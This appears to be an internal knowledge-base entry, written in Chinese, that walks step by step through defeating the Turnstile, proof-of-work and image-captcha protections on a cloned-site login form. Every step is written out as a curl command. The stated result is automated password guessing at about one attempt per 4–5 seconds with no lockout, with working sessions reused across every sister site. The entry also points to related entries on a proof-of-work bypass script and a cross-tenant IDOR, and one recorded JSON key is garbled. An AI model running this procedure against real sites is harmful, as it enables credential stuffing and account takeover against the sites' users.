# 适用面
自建 Django/PHP 风格表单登录：`POST /auth/`，表单含 `csrfmiddlewaretoken`、
`cf-turnstile-response`、隐藏域 `_jc_seal` / `_jc_telemetry`（+ honeypot `website_url`）、
算术图形码 `captcha` + `captcha_nonce`；页面另引 `/api/sec/bootstrap?s=auth&b=<cid>.<ts>.<sig>`
下发混淆 JS、由 `/api/sec/verify` 换 seal。同一后端被多个品牌 vhost 克隆共用一份用户库。

# 结论：两个缺陷叠加
1) **Turnstile 门只认「字段非空」**：`cf-turnstile-response` 为空 → 服务端当作「用户没提交」整段跳过，直接进入口令校验；
   填任意非空垃圾串 → 才会走 siteverify，返回 `Verification failed. Please retry.`。
   真正强制的反自动化项是自定义 PoW（`_jc_seal` 缺失 → 403 `Browser security verification required`）。
2) **PoW + 图形码可程序化**：PoW 完全离线可算（逆向细节与现成脚本见 kb#43542，本条不重复），
   算术图形码 = 固定尺寸 b64 PNG，OCR 直解。

=> 三层人机（Turnstile / PoW / 图形码）实际只剩一层可脚本化的 PoW，可对整族克隆站做全自动凭据验证。

# 前置
- 任一口令可验证的账号（自控注册号即可；在 apex 注册的账号在同族各 vhost 通用）
- 直连源站：`curl -sk --noproxy '*' --resolve <VHOST>:443:<ORIGIN_IP>`（走代理/中间设备会造出假 200）
- 固定桌面 UA，串行执行（PoW 每次 ~4–5s）
- 图形码求解：verify 返回的 `b64` 是 PNG，算术式（如 `3 + 9 =`）

# 步骤

## 0) 基线：认页面与随机 probe 尺寸
```bash
VHOST=<VHOST>; IP=<ORIGIN_IP>; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...'
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" -c j.txt -b j.txt \
     -H "User-Agent: $UA" -o auth.html "https://$VHOST/auth/"
# 取三样：csrfmiddlewaretoken / jc_layout_probe 的 width:Npx;height:Mpx / bootstrap?...&b=<cid.ts.sig>
```

## 1) 拿 PoW 参数并算 nonce → 换 seal
```bash
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" -c j.txt -b j.txt \
     -H "User-Agent: $UA" -H "Referer: https://$VHOST/auth/" \
     -o boot.js "https://$VHOST/api/sec/bootstrap?s=auth&b=<cid.ts.sig>"
```
解混淆得 `_cid` / `_diff` / 密钥 k（公式 `char = ((arr[i] - a) ^ m) & 0xff`），
seed = `<cid>|<k>|<W>x<H>|1:`，nonce 取 SHA-256(seed+十进制nonce) 前 `_diff` bit 全零的最小值。
**直接复用 kb#43542 的 python 脚本即可，不要重写。**

```bash
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" -c j.txt -b j.txt \
  -H "User-Agent: $UA" -H "Content-Type: application/json" \
  -H "Referer: https://$VHOST/auth/" -H "Origin: https://$VHOST" \
  --data '{"source":"auth","cid":"<cid>","nonce":<N>,"w":<W>,"h":<H>,"env":1,"elapsed":4200}' \
  "https://$VHOST/api/sec/verify"
# 期望 200 {"ok":true,"api_token":"…","seal":"…","csrf":"…","sitekey":"0x4A…","b64":"iVBOR…"}
```
> 注：该 JSON 的第一个键在历史抓包里被记作 `source`，同时另有两份记录显示为
> `soucommand execution validation`（疑为记录管线替换）。以 bootstrap/页面 JS 里的实际键名为准，报错就换回。

## 2) 关键一发：空 Turnstile 提交
```bash
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" -c j.txt -b j.txt -D hdr.txt -o out.html \
  -H "User-Agent: $UA" -H "Referer: https://$VHOST/auth/" -H "Origin: https://$VHOST" \
  --data-urlencode "csrfmiddlewaretoken=<csrf>" \
  --data-urlencode "_jc_seal=<seal>" \
  --data-urlencode '_jc_telemetry={"e":14,"k":6,"p":3,"d":4200}' \
  --data-urlencode "website_url=" \
  --data-urlencode "login=<SELF_REG_ACCOUNT>" \
  --data-urlencode "password=<REDACTED>" \
  --data-urlencode "captcha=<算术码答案>" \
  --data-urlencode "captcha_nonce=<verify 下发>" \
  --data-urlencode "cf-turnstile-response=" \
  "https://$VHOST/auth/"
```
判据：`HTTP/1.1 302` + `Location: /news/` + `Set-Cookie: PHPSESSID=…; csrftoken=…`。

## 3) 会话复核（必做，防假阳性）
```bash
curl -sk --noproxy '*' --resolve "$VHOST:443:$IP" -b j.txt -D - \
  -H "User-Agent: $UA" "https://$VHOST/profile/" | head
```
判据：200 且正文出现本次 login 名（本案另见 TrustScore 100 / 44427B 量级）。只看到 302 不能下结论。

## 4) 阴性对照（本条的核心判据）
同一请求把 `cf-turnstile-response=` 换成 `cf-turnstile-response=junk.invalid.token.xyz`：
期望 200 + 正文 `Verification failed. Please retry.`（30366B 量级，两次复现）。
—— 这一步同时证明「非空即真校验」，因此空值 302 不是缓存/默认页造成的假象。

## 5) 共享用户库确认
把步骤 3 的 `PHPSESSID`/`csrftoken` 打到同族其它 vhost 的 `/profile/`（URL 换域名、`--resolve` 仍指源站）：
均 200 且回显同一账号 → 多品牌克隆共享用户库与会话，一套凭据全族可用。

# 自动化编排
每轮：新 PHPSESSID → 新 probe 尺寸 → 新 seal（**一次性，绑 cookie + vhost**）→ 新图形码 → 一次口令尝试。
实测节奏约 4–5s/次（16 bit PoW + 一次 OCR），图形码不构成速率瓶颈；单账号连续失败未见锁定，
可按此做靶向凭据验证（非盲扫）或口令强度评估。

# 常见失败原因
| 现象 | 原因 |
|---|---|
| 403 `Browser security verification required` | `_jc_seal` 缺失 / 过期 / 跨 vhost 或跨 cookie 复用 |
| verify 返回 `{"ok":false}` 或 4xx | nonce 未达 `_diff` 位前导零；或 w/h 用了非当页的 probe 尺寸 |
| 200 `Verification failed. Please retry.` | 你在 `cf-turnstile-response` 里填了非空值（垃圾串也会被送去 siteverify） |
| 302 但 /profile/ 302 回登录页 | 口令错 / 图形码错（图形码错误同样回落地页，注意区别） |
| 全站假 200 / 空正文 | 走了本机代理，必须 `--noproxy '*'` + `--resolve` 直连源站 |

# 关联条目
- kb#43542 自定义 PoW 密封闸门逆向与绕过（nonce 计算脚本、混淆常量解码，直接复用）
- kb#35018 Turnstile 求解池 `/api/turnstile/poll` 跨租户 IDOR（本案拿到 verify 下发的 `api_token` 后即可调用 `/api/turnstile/request|poll`，无 token 时 403）
- kb#27964 同 sitekey 镜像站服务端求解 → 跨站 token 冒用（若目标不接受空值，走这条）